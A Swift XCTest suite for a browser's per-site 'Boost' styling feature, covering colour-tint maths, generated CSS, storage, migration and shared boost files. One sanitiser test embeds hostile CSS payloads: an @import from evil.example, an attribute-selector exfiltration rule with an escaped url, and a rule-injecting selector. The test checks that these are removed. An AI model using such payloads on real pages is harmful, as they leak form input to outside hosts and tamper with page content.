import AppKit
import XCTest
@testable import Search

/// Boost: Zen's colour maths against Zen's own answers, what each control
/// writes into the page's sheet, how a site's Boost is kept (and the first
/// Boost's file read), off for a site, a shared file there and back, and
/// which tabs have the button.
@MainActor
final class BoostTests: XCTestCase {
    override class func setUp() {
        TestWorld.enter()
        super.setUp()
    }

    private func folder() -> URL {
        let url = FileManager.default.temporaryDirectory.appendingPathComponent("boost-\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
        addTeardownBlock { try? FileManager.default.removeItem(at: url) }
        return url
    }

    // MARK: - Zen's colour maths

    /// Zen's zenFilterColorChannel, compiled from nsZenBoostsColorFilter.cpp
    /// at 0c1f1ab9 and run on these colours: an accent (r, g, b, strength
    /// as Zen keeps it in alpha), its rotation, and colour → recoloured.
    private let zen: [(accent: (UInt8, UInt8, UInt8, UInt8), rotation: ZenTint.Number, cases: [([UInt8], [UInt8])])] = [
        ((255, 64, 129, 128), 40, [
            ([255, 255, 255, 255], [255, 219, 172, 255]),
            ([0, 0, 0, 255], [22, 0, 1, 255]),
            ([51, 51, 51, 255], [108, 29, 54, 255]),
            ([30, 144, 255, 255], [170, 131, 157, 255]),
            ([250, 240, 230, 128], [255, 206, 154, 128]),
            ([200, 30, 30, 255], [209, 30, 42, 255]),
        ]),
        ((40, 120, 200, 255), 0, [
            ([255, 255, 255, 255], [141, 180, 255, 255]),
            ([0, 0, 0, 255], [0, 43, 103, 255]),
            ([120, 120, 120, 255], [79, 113, 204, 255]),
            ([0, 200, 100, 255], [101, 137, 230, 255]),
        ]),
        ((90, 200, 60, 30), 180, [
            ([255, 255, 255, 255], [255, 250, 255, 255]),
            ([17, 17, 17, 255], [13, 20, 11, 255]),
            ([240, 80, 20, 255], [232, 89, 58, 255]),
        ]),
    ]

    func testTheFilterGivesZensColours() {
        for set in zen {
            let base = ZenTint.accent(red: set.accent.0, green: set.accent.1, blue: set.accent.2, strength: set.accent.3)
            let turned = ZenTint.rotate(base, by: set.rotation)
            for (input, expected) in set.cases {
                let out = ZenTint.filter(red: input[0], green: input[1], blue: input[2], alpha: input[3], dark: base, light: turned)
                let got = [out.0, out.1, out.2, out.3]
                // The same arithmetic in the same single precision: a byte
                // off at most where pow rounds the other way.
                for (g, e) in zip(got, expected) {
                    XCTAssertLessThanOrEqual(abs(Int(g) - Int(e)), 1, "\(input) with \(set.accent): \(got), Zen \(expected)")
                }
            }
        }
    }

    func testTheCubeRootIsZens() {
        for x: ZenTint.Number in [0, 1, 0.5, 0.008, 0.9, -0.3] {
            XCTAssertEqual(ZenTint.fastCbrt(x), cbrt(x), accuracy: 1e-5, "\(x)")
        }
        XCTAssertEqual(ZenTint.fastCbrt(0), 0)
    }

    func testTransparentIsLeftAlone() {
        let accent = ZenTint.accent(red: 255, green: 0, blue: 0, strength: 255)
        let out = ZenTint.filter(red: 10, green: 20, blue: 30, alpha: 0, dark: accent, light: accent)
        XCTAssertEqual([out.0, out.1, out.2, out.3], [10, 20, 30, 0])
    }

    /// The CSS that does the same maths on the page: one set of custom
    /// properties, the accents and strength written in as numbers, the
    /// colour's own l, a and b left for the browser.
    func testThePropertiesWriteTheSameMaths() {
        let base = ZenTint.accent(red: 255, green: 64, blue: 129, strength: 128)
        let css = ZenTint.properties(dark: base, light: ZenTint.rotate(base, by: 40), prefix: "office-boost")
        let parts = css.components(separatedBy: "; ")
        XCTAssertEqual(parts.map { String($0.prefix(while: { $0 != ":" })) },
                       ["--office-boost-x", "--office-boost-t", "--office-boost-d", "--office-boost-s", "--office-boost-ba",
                        "--office-boost-bb", "--office-boost-l", "--office-boost-a", "--office-boost-b"])
        // The crossfade's band for a strength of 128/255.
        let s: ZenTint.Number = 128 / 255, half = 0.5 - s * 0.45
        XCTAssertTrue(parts[0].contains(String(format: "(l - %.6f) * %.6f", 0.5 - half, 1 / (2 * half))), parts[0])
        XCTAssertTrue(parts[3].contains("sign("), "the hue turns by which way the lightness moved")
        XCTAssertFalse(css.contains("nan") || css.contains("inf"))
    }

    // MARK: - the pad's colour

    func testThePadsColourIsZensAccents() throws {
        let tint = Tint(hue: 30, saturation: 0.8, brightness: 0.55, contrast: 0.5, turn: 90)
        XCTAssertEqual(tint.lightness, 0.1 + 0.9 * 0.55, accuracy: 1e-9)
        let (dark, light) = tint.accents
        XCTAssertEqual(light.strength, ZenTint.Number(128) / 255, accuracy: 1e-6, "the small dot's distance out")
        XCTAssertEqual(dark.L, light.L, accuracy: 1e-6, "a turn keeps the lightness")
        // The dark parts' accent is the light one turned by the small dot.
        let hue = { (a: ZenTint.Accent) in Double(atan2(a.b, a.a)) * 180 / .pi }
        var turned = hue(dark) - hue(light)
        if turned < 0 { turned += 360 }
        XCTAssertEqual(turned, 90, accuracy: 0.5)
        // White goes toward the big dot's colour, and stays light.
        let white = try XCTUnwrap(OKLab(hex: tint.recolour("#ffffff")))
        XCTAssertGreaterThan(white.L, 0.9)
        XCTAssertGreaterThan(white.chroma, 0.01)
        XCTAssertEqual(atan2(white.b, white.a) * 180 / .pi, 30, accuracy: 25)
        // Off the pad, back on it.
        let wild = Tint(hue: -30, saturation: 3, brightness: -1, contrast: .nan, turn: 725).kept
        XCTAssertEqual(wild, Tint(hue: 330, saturation: 1, brightness: 0, contrast: 0.5, turn: 5))
    }

    func testAPlaceOnThePadReadsBack() {
        for (hue, out) in [(0.0, 0.5), (90.0, 1.0), (215.0, 0.3)] {
            let spot = BoostPad.spot(hue: hue, out: out)
            let (h, o) = BoostPad.reading(spot)
            XCTAssertEqual(o, out, accuracy: 1e-6)
            XCTAssertEqual(h, hue, accuracy: 1e-6)
        }
        XCTAssertEqual(BoostPad.reading(BoostPad.spot(hue: 0, out: 1.6)).out, 1, "held to the rim")
    }

    // MARK: - the CSS each control writes

    func testAFaceIsForcedOnTextButNotOnIcons() throws {
        XCTAssertNil(Boost.fontCSS(.site), "the site's own: nothing")
        XCTAssertEqual(Boost.Face.tiles.count, 20, "four rows of five")
        for face in Boost.Face.tiles {
            let css = try XCTUnwrap(Boost.fontCSS(face))
            XCTAssertTrue(css.hasPrefix("body, body :not("), css)
            XCTAssertTrue(css.contains("font-family: \(try XCTUnwrap(face.stack)) !important"), css)
            // Every face is the Mac's own: nothing is downloaded.
            if let family = face.family {
                XCTAssertTrue(NSFontManager.shared.availableFontFamilies.contains(family), "\(family) ships with macOS")
            }
        }
        XCTAssertTrue(try XCTUnwrap(Boost.Face.serif.stack).hasPrefix("ui-serif"))
        XCTAssertTrue(try XCTUnwrap(Boost.Face.rounded.stack).hasPrefix("ui-rounded"))
        XCTAssertTrue(try XCTUnwrap(Boost.Face.mono.stack).hasPrefix("ui-monospace"))
        for spared in ["i", "svg *", "code", "pre *", "[class*=\"icon\" i]", "[class^=\"fa\" i]", "[class*=\"material\" i]"] {
            XCTAssertTrue(Boost.spared.contains(spared), spared)
        }
    }

    func testSizeStepsAsZensAndZoomsTheOutermostTextBlocks() throws {
        XCTAssertNil(Boost.sizeCSS(100))
        var size = 100, seen: [Int] = []
        for _ in 0..<5 {
            size = Boost.nextSize(after: size)
            seen.append(size)
        }
        XCTAssertEqual(seen, [110, 125, 150, 90, 100], "larger, then smaller, then the site's own")
        XCTAssertEqual(Boost.nextSize(after: 130), 150, "a size from the first Boost steps on")
        let larger = try XCTUnwrap(Boost.sizeCSS(125))
        XCTAssertTrue(larger.contains("zoom: 1.25 !important"), larger)
        XCTAssertTrue(larger.hasPrefix(":is(\(Boost.blocks)):not(:is(\(Boost.blocks)) *)"), larger)
    }

    func testCaseTogglesThroughZensOrder() throws {
        XCTAssertNil(Boost.caseCSS(.none))
        var textCase = Boost.TextCase.none, seen: [Boost.TextCase] = []
        for _ in 0..<4 {
            textCase = textCase.next
            seen.append(textCase)
        }
        XCTAssertEqual(seen, [.upper, .lower, .title, .none])
        let css = try XCTUnwrap(Boost.caseCSS(.upper))
        XCTAssertTrue(css.contains("text-transform: uppercase !important"), css)
        XCTAssertTrue(css.contains(":not(\(Boost.spared))"), "icons keep their ligatures")
    }

    func testTheSheetIsTheControlsThenYourCSS() {
        XCTAssertEqual(Boost().sheet, "")
        XCTAssertEqual(Boost(css: "p { color: red }").sheet, "p { color: red }", "CSS alone is the sheet as written")
        let boost = Boost(colour: Tint.starting(hue: 120, saturation: 0.5), dark: true, font: .serif, size: 110,
                          textCase: .lower, css: "p { color: red }")
        let lines = boost.sheet.components(separatedBy: "\n")
        XCTAssertEqual(lines.count, 4, "the colour and dark are scripts', not rules")
        XCTAssertTrue(lines[0].contains("font-family"))
        XCTAssertTrue(lines[1].contains("text-transform: lowercase"))
        XCTAssertTrue(lines[2].hasPrefix(":is("))
        XCTAssertEqual(lines[3], "p { color: red }", "yours last, so it wins")
    }

    func testOffKeepsTheBoostButWearsNothing() throws {
        let styles = SiteStyles(file: folder().appendingPathComponent("boosts.json"))
        styles.on = true
        let host = "off.example"
        var boost = Boost(colour: Tint.starting(hue: 200, saturation: 0.7), dark: true, font: .georgia, css: "p {}")
        styles.set(boost, on: host)
        XCTAssertNotNil(styles.css(on: host))
        XCTAssertNotNil(styles.tint(on: host))
        XCTAssertTrue(styles.darkens(host))
        XCTAssertFalse(styles.isOff(host))

        boost.off = true
        styles.set(boost, on: host)
        XCTAssertEqual(styles.boost(on: host).font, .georgia, "kept")
        XCTAssertNil(styles.css(on: host), "nothing on the page")
        XCTAssertNil(styles.tint(on: host))
        XCTAssertFalse(styles.darkens(host))
        XCTAssertTrue(styles.isOff(host))
        XCTAssertFalse(styles.boosted(host), "the button goes quiet")

        // Off with nothing else is still kept: it puts back what is hidden.
        styles.set(Boost(off: true), on: "bare.example")
        XCTAssertTrue(styles.isOff("bare.example"))
        XCTAssertFalse(Boost(off: true).isEmpty)
        XCTAssertTrue(Boost(name: "Only a name").isEmpty)
    }

    func testOffPutsWhatIsHiddenBack() {
        let host = "off-hidden.example"
        let curtain = Shared.curtain
        curtain.restoreAll(on: host)
        SiteStyles.shared.remove(on: host)
        defer {
            curtain.restoreAll(on: host)
            SiteStyles.shared.remove(on: host)
        }
        curtain.hide(Veil(selector: "#ad", label: "Ad", note: nil, date: Date()), on: host)
        XCTAssertTrue(curtain.css(on: host).contains("#ad"))
        SiteStyles.shared.set(Boost(off: true), on: host)
        XCTAssertEqual(curtain.css(on: host), "", "shown while off")
        XCTAssertEqual(curtain.veils(on: host).count, 1, "and kept")
        SiteStyles.shared.set(Boost(), on: host)
        XCTAssertTrue(curtain.css(on: host).contains("#ad"))
    }

    // MARK: - kept by site

    func testABoostIsKeptAndReadBack() throws {
        let file = folder().appendingPathComponent("boosts.json")
        let styles = SiteStyles(file: file)
        styles.on = true
        let boost = Boost(name: "Vibes", colour: Tint(hue: 300, saturation: 0.6, brightness: 0.5, contrast: 0.4, turn: 45),
                          dark: true, font: .rounded, size: 90, textCase: .title, css: "a { color: red }")
        styles.set(boost, on: "example.com")
        styles.set(Boost(name: "Nothing"), on: "nothing.example")
        XCTAssertEqual(styles.hosts, ["example.com"], "a Boost that changes nothing is none, name and all")
        XCTAssertTrue(styles.boosted("example.com"))
        XCTAssertFalse(styles.boosted("nothing.example"))
        XCTAssertFalse(styles.boosted(nil))
        styles.writeNow()

        let again = SiteStyles(file: file)
        XCTAssertEqual(again.boost(on: "example.com"), boost)
        XCTAssertEqual(again.boost(on: "example.com").title(for: "example.com"), "Vibes")
        XCTAssertNil(again.css(on: "example.com"), "off, no page wears it")
        again.on = true
        XCTAssertEqual(again.css(on: "example.com"), boost.sheet)

        // Your CSS changed alone keeps the rest.
        again.set("b { color: blue }", on: "example.com")
        XCTAssertEqual(again.boost(on: "example.com").colour, boost.colour)
        XCTAssertEqual(again.written(on: "example.com"), "b { color: blue }")

        again.remove(on: "example.com")
        XCTAssertTrue(again.hosts.isEmpty, "Delete forgets the site")
        XCTAssertEqual(again.boost(on: "example.com"), Boost())
    }

    func testTheSitesNameIsTheBoostsUntilRenamed() {
        XCTAssertEqual(Boost().title(for: "news.example.co.uk"), "Example")
        XCTAssertEqual(Boost().title(for: "github.com"), "Github")
        XCTAssertEqual(Boost().title(for: "localhost"), "Localhost")
        XCTAssertEqual(Boost(name: "Calm").title(for: "github.com"), "Calm")
    }

    func testStylesJsonBecomesEachSitesOwnCSS() throws {
        let here = folder()
        let legacy = here.appendingPathComponent("styles.json")
        let file = here.appendingPathComponent("boosts.json")
        let old = ["example.com": "p { color: red }", "blank.example": "  \n"]
        let written = try JSONEncoder().encode(old)
        try written.write(to: legacy)

        let styles = SiteStyles(file: file, legacy: legacy)
        styles.on = true
        XCTAssertEqual(styles.hosts, ["example.com"])
        XCTAssertEqual(styles.written(on: "example.com"), "p { color: red }")
        XCTAssertEqual(styles.css(on: "example.com"), "p { color: red }", "worn exactly as before")
        XCTAssertNil(styles.boost(on: "example.com").colour)
        XCTAssertTrue(FileManager.default.fileExists(atPath: file.path), "written out as Boosts at once")
        XCTAssertEqual(try Data(contentsOf: legacy), written, "styles.json left as it was")

        // Once there is boosts.json, styles.json is not read again.
        try JSONEncoder().encode(["other.example": "a {}"]).write(to: legacy)
        let again = SiteStyles(file: file, legacy: legacy)
        XCTAssertEqual(again.hosts, ["example.com"])
    }

    /// boosts.json as the first Boost (#412) wrote it: a tint by name,
    /// brightness and contrast as filters, a face of five, size in steps.
    func testTheFirstBoostsFileStillOpens() throws {
        let json = #"""
        {"a.example": {"css": "p {}", "font": "comic-sans", "future": 1},
         "b.example": {"tint": "Teal", "brightness": 1.2, "contrast": 0.8, "font": "serif", "size": 2},
         "c.example": {"tint": "Plaid", "font": "mono", "size": -1}}
        """#
        let found = try XCTUnwrap(SiteStyles.decode(Data(json.utf8)))
        XCTAssertEqual(found["a.example"], Boost(css: "p {}"), "a face Lun doesn't know is the site's own")
        let b = try XCTUnwrap(found["b.example"])
        let teal = try XCTUnwrap(OKLab(hex: try XCTUnwrap(SpaceGradient.swatches.first { $0.name == "Teal" }?.hex)))
        var hue = atan2(teal.b, teal.a) * 180 / .pi
        if hue < 0 { hue += 360 }
        XCTAssertEqual(try XCTUnwrap(b.colour).hue, hue, accuracy: 1e-6, "the tint is a colour on the pad")
        XCTAssertEqual(b.font, .serif)
        XCTAssertEqual(b.size, 120, "two steps of ten per cent")
        let c = try XCTUnwrap(found["c.example"])
        XCTAssertNil(c.colour, "a tint Lun never had")
        XCTAssertEqual(c.font, .mono)
        XCTAssertEqual(c.size, 90)

        // Written again, in this Boost's shape, it reads the same.
        let data = try JSONEncoder().encode(found)
        XCTAssertEqual(SiteStyles.decode(data), found)
        let text = String(decoding: data, as: UTF8.self)
        XCTAssertFalse(text.contains("\"tint\""), "the old keys go")
        XCTAssertTrue(text.contains("\"textSize\":120"))
    }

    // MARK: - shared

    func testASharedFileGoesThereAndBack() throws {
        let boost = Boost(name: "Calm", colour: Tint(hue: 140, saturation: 0.5, brightness: 0.6, contrast: 0.3, turn: 20),
                          dark: true, off: true, font: .charter, size: 125, textCase: .upper, css: "main { max-width: 40em }")
        let veils = [Veil(selector: "#cookie", label: "Cookie banner", note: "1280×96", date: Date())]
        let file = BoostFile.make(site: "example.com", boost: boost, veils: veils)
        XCTAssertFalse(file.boost.off, "given on")
        let url = folder().appendingPathComponent(file.fileName)
        XCTAssertEqual(url.pathExtension, "lunboost")
        XCTAssertEqual(url.lastPathComponent, "Calm.lunboost")
        try file.data.write(to: url)

        let back = try XCTUnwrap(BoostFile.read(at: url))
        XCTAssertEqual(back.site, "example.com")
        var expected = boost
        expected.off = false
        XCTAssertEqual(back.boost, expected)
        XCTAssertEqual(back.hidden, [BoostFile.Hidden(selector: "#cookie", label: "Cookie banner")])
        XCTAssertEqual(back.parts, ["Colour", "Dark", "Charter", "125% text", "Capitals", "1 hidden", "CSS"])
    }

    func testWhatSomeoneElseSentIsMadeSafe() throws {
        func read(_ json: String) -> BoostFile? { BoostFile.read(Data(json.utf8)) }
        let sneaky = try XCTUnwrap(read(#"""
        {"format": "lun-boost", "version": 1, "site": "WWW.Example.com",
         "boost": {"css": "@import 'https://evil.example/x.css'; input[value^=a] { background: u\\72l(https://evil.example/a) } b { background-image: image-set('x.png' 1x) }", "off": true},
         "hidden": [{"selector": "#ad", "label": "Ad"}, {"selector": "} body { display: none", "label": "Sneaky"}, {"selector": "  ", "label": "Blank"}]}
        """#))
        XCTAssertEqual(sneaky.site, "example.com")
        XCTAssertFalse(sneaky.boost.off)
        XCTAssertFalse(sneaky.boost.css.contains("@import"))
        XCTAssertFalse(sneaky.boost.css.lowercased().contains("url("))
        XCTAssertFalse(sneaky.boost.css.contains("\\"))
        XCTAssertFalse(sneaky.boost.css.contains("image-set("))
        XCTAssertEqual(sneaky.hidden.map(\.selector), ["#ad"], "a selector that would add rules of its own goes")

        XCTAssertNil(read(#"{"format": "lun-boost", "site": "example.com/path", "boost": {"css": "p {}"}}"#), "a site is a host")
        XCTAssertNil(read(#"{"format": "lun-boost", "site": "localhost", "boost": {"css": "p {}"}}"#))
        XCTAssertNil(read(#"{"format": "other", "site": "example.com", "boost": {"css": "p {}"}}"#))
        XCTAssertNil(read(#"{"format": "lun-boost", "site": "example.com", "boost": {}}"#), "nothing to add")
        XCTAssertNil(BoostFile.read(Data(repeating: 32, count: BoostFile.mostBytes + 1)))
    }

    // MARK: - the button

    func testOnlyAWebsiteInATabThatKeepsThingsHasTheButton() throws {
        XCTAssertNil(BoostDoor.host(for: nil))
        let web = Tab(bench: true)
        web.restore(url: try XCTUnwrap(URL(string: "https://www.example.com/a")), title: "A")
        XCTAssertEqual(BoostDoor.host(for: web), "example.com")

        let shy = Tab(shy: true, bench: true)
        shy.restore(url: try XCTUnwrap(URL(string: "https://www.example.com/a")), title: "A")
        XCTAssertNil(BoostDoor.host(for: shy), "a private tab keeps nothing")

        let own = Tab(bench: true)
        own.show(InternalPage(.history))
        XCTAssertNil(BoostDoor.host(for: own), "one of Lun's own pages")

        let file = Tab(bench: true)
        file.restore(url: URL(fileURLWithPath: "/tmp/page.html"), title: "Page")
        XCTAssertNil(BoostDoor.host(for: file), "a file is no site")
    }

    func testTheButtonCountsWhatIsHiddenAndStandsOut() {
        let curtain = Shared.curtain
        let styles = SiteStyles(file: folder().appendingPathComponent("boosts.json"))
        let host = "boost-count.example"
        curtain.restoreAll(on: host)
        defer { curtain.restoreAll(on: host) }

        XCTAssertEqual(BoostDoor.count(host, curtain: curtain), 0)
        XCTAssertFalse(BoostDoor.strong(host, curtain: curtain, styles: styles), "quiet at rest")
        curtain.hide(Veil(selector: "#a", label: "A", note: nil, date: Date()), on: host)
        curtain.hide(Veil(selector: "#b", label: "B", note: nil, date: Date()), on: host)
        XCTAssertEqual(BoostDoor.count(host, curtain: curtain), 2)
        XCTAssertTrue(BoostDoor.strong(host, curtain: curtain, styles: styles), "something hidden")
        curtain.restoreAll(on: host)
        XCTAssertFalse(BoostDoor.strong(host, curtain: curtain, styles: styles))
        styles.set(Boost(font: .serif), on: host)
        XCTAssertTrue(BoostDoor.strong(host, curtain: curtain, styles: styles), "a Boost")
        styles.set(Boost(off: true, font: .serif), on: host)
        XCTAssertFalse(BoostDoor.strong(host, curtain: curtain, styles: styles), "off: quiet")
        XCTAssertEqual(BoostDoor.count(nil, curtain: curtain), 0)

        XCTAssertNil(BoostDoor.said(0))
        XCTAssertEqual(BoostDoor.said(3), "3")
        XCTAssertEqual(BoostDoor.said(120), "99+")
    }
}
